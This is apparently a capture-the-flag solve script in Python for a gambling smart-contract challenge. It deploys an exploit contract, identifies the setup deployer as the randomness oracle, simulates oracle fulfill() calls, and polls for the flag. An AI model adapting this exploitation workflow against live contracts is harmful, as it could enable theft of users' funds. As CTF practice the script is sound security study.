#!/Users/jeromequeck/CTF/.venv/bin/python
import json
import re
import socket
import subprocess
import sys
import time
import shutil
from pathlib import Path

import requests
from eth_account import Account
from eth_utils import keccak
from web3 import Web3


HOST = "challs.nusgreyhats.org"
MENU_PORT = 33267
HTTP_PORT = 33367
HERE = Path(__file__).resolve().parent
SETUP_ABI = [
    {
        "inputs": [],
        "name": "TARGET",
        "outputs": [{"internalType": "contract LetsGoGambling", "name": "", "type": "address"}],
        "stateMutability": "view",
        "type": "function",
    },
    {
        "inputs": [],
        "name": "isSolved",
        "outputs": [{"internalType": "bool", "name": "", "type": "bool"}],
        "stateMutability": "view",
        "type": "function",
    },
]
TARGET_ABI = [
    {
        "inputs": [],
        "name": "legendary",
        "outputs": [{"internalType": "uint256", "name": "", "type": "uint256"}],
        "stateMutability": "view",
        "type": "function",
    }
]
EXPLOIT_ABI = [
    {
        "inputs": [{"internalType": "address", "name": "target_", "type": "address"}],
        "stateMutability": "payable",
        "type": "constructor",
    },
    {
        "inputs": [{"internalType": "uint256", "name": "n", "type": "uint256"}],
        "name": "spam",
        "outputs": [],
        "stateMutability": "nonpayable",
        "type": "function",
    },
]


def recv_all(sock, timeout=120):
    sock.setblocking(False)
    end = time.time() + timeout
    buf = b""
    while time.time() < end:
        try:
            data = sock.recv(4096)
            if not data:
                break
            buf += data
            text = buf.decode(errors="replace")
            if "setup contract:" in text:
                return text
        except BlockingIOError:
            time.sleep(0.1)
    return buf.decode(errors="replace")


def menu(action, extra=None, timeout=180):
    s = socket.create_connection((HOST, MENU_PORT), timeout=20)
    s.recv(4096)
    s.sendall(str(action).encode() + b"\n")
    if extra is not None:
        time.sleep(0.2)
        s.sendall(extra.encode() + b"\n")
    text = recv_all(s, timeout)
    s.close()
    return text


def launch():
    text = menu(1, timeout=240)
    print(text, flush=True)
    uuid = re.search(r"uuid:\s*([0-9a-f-]{36})", text)
    pk = re.search(r"private key:\s*(0x[0-9a-fA-F]+)", text)
    setup = re.search(r"setup contract:\s*(0x[0-9a-fA-F]{40})", text)
    if not (uuid and pk and setup):
        raise RuntimeError("failed to parse launch output")
    return uuid.group(1), pk.group(1), Web3.to_checksum_address(setup.group(1))


def rpc(uuid):
    return Web3(Web3.HTTPProvider(f"http://{HOST}:{HTTP_PORT}/{uuid}", request_kwargs={"timeout": 10}))


def tx(w3, pk, to, data=b"", value=0, gas=30_000_000):
    acct = Account.from_key(pk)
    raw = {
        "value": value,
        "data": data,
        "gas": gas,
        "gasPrice": 0,
        "nonce": w3.eth.get_transaction_count(acct.address),
        "chainId": w3.eth.chain_id,
    }
    if to is not None:
        raw["to"] = to
    signed = acct.sign_transaction(raw)
    h = w3.eth.send_raw_transaction(signed.raw_transaction)
    rcpt = w3.eth.wait_for_transaction_receipt(h, timeout=120)
    if rcpt.status != 1:
        raise RuntimeError(f"tx reverted: {h.hex()}")
    return rcpt


def compile_exploit():
    artifact = HERE / "out" / "Exploit.sol" / "Exploit.json"
    if not shutil.which("forge") and artifact.exists():
        data = json.loads(artifact.read_text())
        return data["bytecode"]["object"], data["abi"]
    cmd = ["forge", "build", "--root", str(HERE), "--contracts", str(HERE / "src")]
    subprocess.check_call(cmd, cwd=HERE)
    data = json.loads(artifact.read_text())
    return data["bytecode"]["object"], data["abi"]


def get_flag(uuid):
    text = menu(3, uuid, timeout=30)
    print(text, flush=True)
    m = re.search(r"grey\{[^}]+\}", text)
    return m.group(0) if m else None


def call_retry(fn, tries=8, delay=1):
    last = None
    for _ in range(tries):
        try:
            return fn()
        except Exception as e:
            last = e
            time.sleep(delay)
    raise last


def find_oracle(w3, setup_addr):
    latest = w3.eth.block_number
    for b in range(max(0, latest - 30), latest + 1):
        block = w3.eth.get_block(b, full_transactions=True)
        for t in block.transactions:
            if t["to"] is None:
                rcpt = w3.eth.get_transaction_receipt(t["hash"])
                if rcpt.contractAddress and rcpt.contractAddress.lower() == setup_addr.lower():
                    return t["from"]
    raise RuntimeError("could not find setup deployer/oracle")


def simulate_classifier(w3, oracle, target_addr, request_id):
    fulfill = Web3.keccak(text="fulfill(uint256,bytes32)")[:4]

    def calldata(x):
        return fulfill + request_id.to_bytes(32, "big") + x.to_bytes(32, "big")

    ok = w3.eth.call({"from": oracle, "to": target_addr, "data": calldata(0)})
    try:
        w3.eth.call({"from": oracle, "to": target_addr, "data": calldata(50)})
        raise RuntimeError("classifier allowed common roll")
    except Exception:
        pass
    return ok


def main():
    if len(sys.argv) == 4:
        uuid, pk, setup_addr = sys.argv[1], sys.argv[2], Web3.to_checksum_address(sys.argv[3])
    else:
        uuid, pk, setup_addr = launch()

    bytecode, exploit_abi = compile_exploit()
    w3 = rpc(uuid)
    player = Account.from_key(pk).address
    setup = w3.eth.contract(address=setup_addr, abi=SETUP_ABI)
    target_addr = setup.functions.TARGET().call()
    target = w3.eth.contract(address=target_addr, abi=TARGET_ABI)
    oracle = find_oracle(w3, setup_addr)
    print(f"uuid={uuid}")
    print(f"player={player}")
    print(f"setup={setup_addr}")
    print(f"target={target_addr}")
    print(f"oracle={oracle}")

    exploit_contract = w3.eth.contract(abi=exploit_abi, bytecode=bytecode)
    deploy_data = exploit_contract.constructor(target_addr, 360).build_transaction({"value": w3.to_wei(10, "ether")})["data"]
    rcpt = tx(w3, pk, None, deploy_data, value=w3.to_wei(10, "ether"))
    exploit_addr = rcpt.contractAddress
    exploit = w3.eth.contract(address=exploit_addr, abi=EXPLOIT_ABI)
    print(f"exploit={exploit_addr}")

    for i in range(105):
        leg = call_retry(lambda: target.functions.legendary().call(), tries=3)
        solved = call_retry(lambda: setup.functions.isSolved().call(), tries=3)
        print(f"legendary={leg} solved={solved}", flush=True)
        if solved:
            flag = get_flag(uuid)
            if flag:
                print(f"FLAG={flag}")
                return 0
            raise RuntimeError("solved but flag not returned")
        time.sleep(0.75)
    raise RuntimeError("not solved before retry budget expired")


if __name__ == "__main__":
    raise SystemExit(main())
